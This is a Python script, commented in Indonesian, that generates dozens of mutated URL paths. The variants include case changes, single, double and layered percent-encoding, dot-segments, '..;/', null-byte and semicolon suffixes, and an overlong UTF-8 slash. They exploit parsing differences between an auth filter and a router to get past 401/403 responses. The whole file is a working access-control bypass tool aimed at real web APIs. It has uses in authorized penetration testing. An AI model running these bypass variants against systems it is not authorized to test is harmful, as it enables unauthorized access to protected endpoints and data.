#!/usr/bin/env python3
"""mutate_path.py — generator varian path untuk uji differential filter-vs-router.

Dipakai saat route mengembalikan 401/403: filter auth membandingkan string
mentah, sedangkan router men-decode/menormalisasi path. Generator ini membuat
varian deterministik (bukan mengandalkan ide model), lalu diff_probe.py yang
menilai divergence.

Pemakaian:
  python3 mutate_path.py https://api.example.com/api/ws/kunden
  python3 mutate_path.py https://api.example.com/api/ws/kunden --json --limit 80

Keluaran plain:  <label>\t<url>
Keluaran JSON :  {"control": {...}, "variants": [{label,url,path}...]}

Catatan: URL dibentuk apa adanya. Kirim dengan klien yang TIDAK menormalisasi
path (diff_probe.py memakai http.client, atau curl --path-as-is).
"""

from __future__ import annotations

import argparse
import json
import sys
from urllib.parse import quote, urlsplit, urlunsplit


def pct(ch: str) -> str:
    return "%" + format(ord(ch), "02X")


def with_path(url: str, path: str) -> str:
    u = urlsplit(url)
    return urlunsplit((u.scheme, u.netloc, path, u.query, ""))


def path_and_query(url: str) -> tuple[str, str]:
    u = urlsplit(url)
    return u.path or "/", u.query


def segments(path: str) -> list[str]:
    return [s for s in path.split("/") if s]


def _add(out: list[dict], seen: set[str], label: str, url: str, path: str, query: str) -> None:
    u = urlsplit(url)
    if "?" in path:
        full = urlunsplit((u.scheme, u.netloc, path, "", ""))
    else:
        full = urlunsplit((u.scheme, u.netloc, path, query, ""))
    key = path + ("?" + query if query and "?" not in path else "")
    if key in seen:
        return
    seen.add(key)
    out.append({"label": label, "url": full, "path": key})


def generate(url: str, limit: int = 80) -> list[dict]:
    """Hasilkan varian path deterministik; control selalu indeks 0."""
    path, query = path_and_query(url)
    segs = segments(path)
    out: list[dict] = []
    seen: set[str] = set()
    _add(out, seen, "control", url, path, query)

    # 1. Case per segmen (filter prefix case-sensitive, router tidak).
    for i, seg in enumerate(segs):
        if not seg or seg[0].isdigit():
            continue
        new = segs[:]
        new[i] = seg[0].upper() + seg[1:]
        _add(out, seen, f"case-seg{i + 1}", url, "/" + "/".join(new), query)
    if segs:
        _add(out, seen, "case-all", url, "/" + "/".join(s.upper() for s in segs), query)

    # 2. Percent-encode karakter pertama tiap segmen (/%61pi/ws/kunden).
    for i, seg in enumerate(segs):
        if not seg or "%" in seg:
            continue
        new = segs[:]
        new[i] = pct(seg[0]) + seg[1:]
        _add(out, seen, f"enc-first-seg{i + 1}", url, "/" + "/".join(new), query)

    # 3. Percent-encode satu segmen penuh.
    for i, seg in enumerate(segs):
        if not seg or "%" in seg:
            continue
        new = segs[:]
        new[i] = "".join(pct(c) if c.isalnum() or c in "-._~" else c for c in seg)
        _add(out, seen, f"enc-seg{i + 1}", url, "/" + "/".join(new), query)

    # 3b. Encode karakter di posisi lain (router bisa decode bertahap).
    for i, seg in enumerate(segs):
        for j, ch in enumerate(seg):
            if j == 0 or not ch.isalnum():
                continue
            new = segs[:]
            new[i] = seg[:j] + pct(ch) + seg[j + 1:]
            _add(out, seen, f"enc-pos{i + 1}-{j + 1}", url, "/" + "/".join(new), query)

    # 4. Double-encode karakter pertama (filter decode 1x, router 2x).

    for i, seg in enumerate(segs):
        if not seg or "%" in seg:
            continue
        new = segs[:]
        new[i] = pct("%") + format(ord(seg[0]), "02X") + seg[1:]
        _add(out, seen, f"double-enc-seg{i + 1}", url, "/" + "/".join(new), query)

    # 5. Separator / dot-segment / prefix.
    _add(out, seen, "double-slash", url, "//" + path.lstrip("/"), query)
    _add(out, seen, "dot-prefix", url, "/./" + path.lstrip("/"), query)
    _add(out, seen, "encoded-slash", url, path.replace("/", "/%2F", 1), query)
    _add(out, seen, "all-double-slash", url, path.replace("/", "//"), query)
    _add(out, seen, "all-dot-slash", url, path.replace("/", "/./"), query)
    _add(out, seen, "trailing-slash", url, path + "/", query)
    _add(out, seen, "trailing-dot", url, path + "/.", query)
    _add(out, seen, "trailing-dotdot-semicolon", url, path + "/..;/", query)
    if segs:
        parent = "/" + "/".join(segs[:-1])
        _add(out, seen, "dotdot-last", url, parent + "/x/../" + segs[-1], query)
    if len(segs) >= 2:
        _add(out, seen, "dotdot-mid", url, "/" + "/".join(segs[:-1]) + "/x/../" + segs[-1], query)

    # 6. Suffix / path-parameter / terminator.
    for label, suffix in (
        ("semicolon", ";"),
        ("semicolon-css", ";.css"),
        ("pct-semicolon", "%3B"),
        ("space", "%20"),
        ("tab", "%09"),
        ("newline", "%0A"),
        ("null", "%00"),
        ("question", "?"),
        ("hash", "%23"),
        ("json", ".json"),
        ("css", ".css"),
    ):
        _add(out, seen, f"trail-{label}", url, path + suffix, query)

    # 7. Semicolon per segmen (matrix param).
    for i, seg in enumerate(segs):
        new = segs[:]
        new[i] = seg + ";"
        _add(out, seen, f"semicolon-seg{i + 1}", url, "/" + "/".join(new), query)

    # 7b. Trailing terminator per segmen (filter vs parser).
    for i, seg in enumerate(segs):
        for label, suffix in (
            ("space", "%20"),
            ("tab", "%09"),
            ("null", "%00"),
            ("dot", "."),
            ("semicolon", ";"),
            ("pct-semicolon", "%3B"),
            ("json", ".json"),
            ("css", ".css"),
            ("pct-dot", "%2E"),
        ):
            new = segs[:]
            new[i] = seg + suffix
            _add(out, seen, f"{label}-seg{i + 1}", url, "/" + "/".join(new), query)

    # 8. Unicode overlong slash (jarang, tapi murah).
    _add(out, seen, "overlong-slash", url, path.replace("/", "/%C0%AF", 1), query)

    # 9. Query dipindah ke path (filter yang membandingkan full path).
    if query:
        _add(out, seen, "query-in-path", url, path + "%3F" + query, "")

    # 10. Padding berlapis: path pendek tetap dapat >=40 varian sweep.
    layer = 0
    while len(out) < 41 and layer < 24:
        layer += 1
        for i, seg in enumerate(segs):
            for j, ch in enumerate(seg):
                if not ch:
                    continue
                new = segs[:]
                new[i] = seg[:j] + ("%25" * layer) + pct(ch) + seg[j + 1:]
                _add(out, seen, f"enc-layer{layer}-pos{i + 1}-{j + 1}", url, "/" + "/".join(new), query)
                if len(out) >= 41:
                    break
            if len(out) >= 41:
                break

    return out[:limit]



def main() -> int:
    p = argparse.ArgumentParser(description="Generate path mutation variants (no network).")
    p.add_argument("url")
    p.add_argument("--limit", type=int, default=80)
    p.add_argument("--json", action="store_true", dest="as_json")
    args = p.parse_args()

    if "://" not in args.url:
        print("URL harus absolut, mis. https://host/path", file=sys.stderr)
        return 2

    variants = generate(args.url, args.limit)
    if args.as_json:
        print(json.dumps({"control": variants[0], "variants": variants}, ensure_ascii=False))
        return 0
    for v in variants:
        print(f"{v['label']}\t{v['url']}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
